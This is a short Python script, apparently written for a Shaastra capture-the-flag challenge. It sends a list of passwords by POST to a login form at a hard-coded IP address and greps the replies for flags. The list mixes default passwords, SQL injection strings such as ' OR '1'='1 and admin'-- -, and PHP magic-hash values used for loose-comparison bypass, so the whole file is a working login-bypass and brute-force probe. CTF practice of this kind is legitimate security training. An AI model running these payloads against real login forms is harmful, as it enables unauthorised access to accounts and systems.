import urllib.request, urllib.error, re, sys

URL = "http://34.14.161.157:8084/"
tests = [
    "admin", "password", "admin123", "shaastra", "Shaastra", "letmein", "root", "toor",
    "' OR '1'='1", "' OR 1=1-- -", "admin'-- -", "admin' OR '1'='1'-- -", "\" OR \"1\"=\"1", "1' OR '1'='1",
    "240610708", "QNKCDZO", "s878926199a", "s155964671a", "aabg7XSs", "aabC9RqS",
    "0e462097431906509019562988736854", "0e830400451993494058024219903391",
    "admin\x00", "test", "", "flag", "Shaastra{test}",
]
for p in tests:
    data = urllib.parse.urlencode({"password": p}).encode()
    req = urllib.request.Request(URL, data=data, method="POST", headers={"Content-Type":"application/x-www-form-urlencoded"})
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            body = r.read().decode('utf-8','replace')
            status = r.status
    except urllib.error.HTTPError as e:
        body = e.read().decode('utf-8','replace'); status = e.code
    alert = re.findall(r'<div class="alert[^>]*>\s*(.*?)\s*</div>', body, re.S)
    shaastra = re.findall(r'Shaastra\{[^}]*\}', body)
    print(repr(p), status, "alert=", alert[:1], "flags=", shaastra, "len=", len(body))
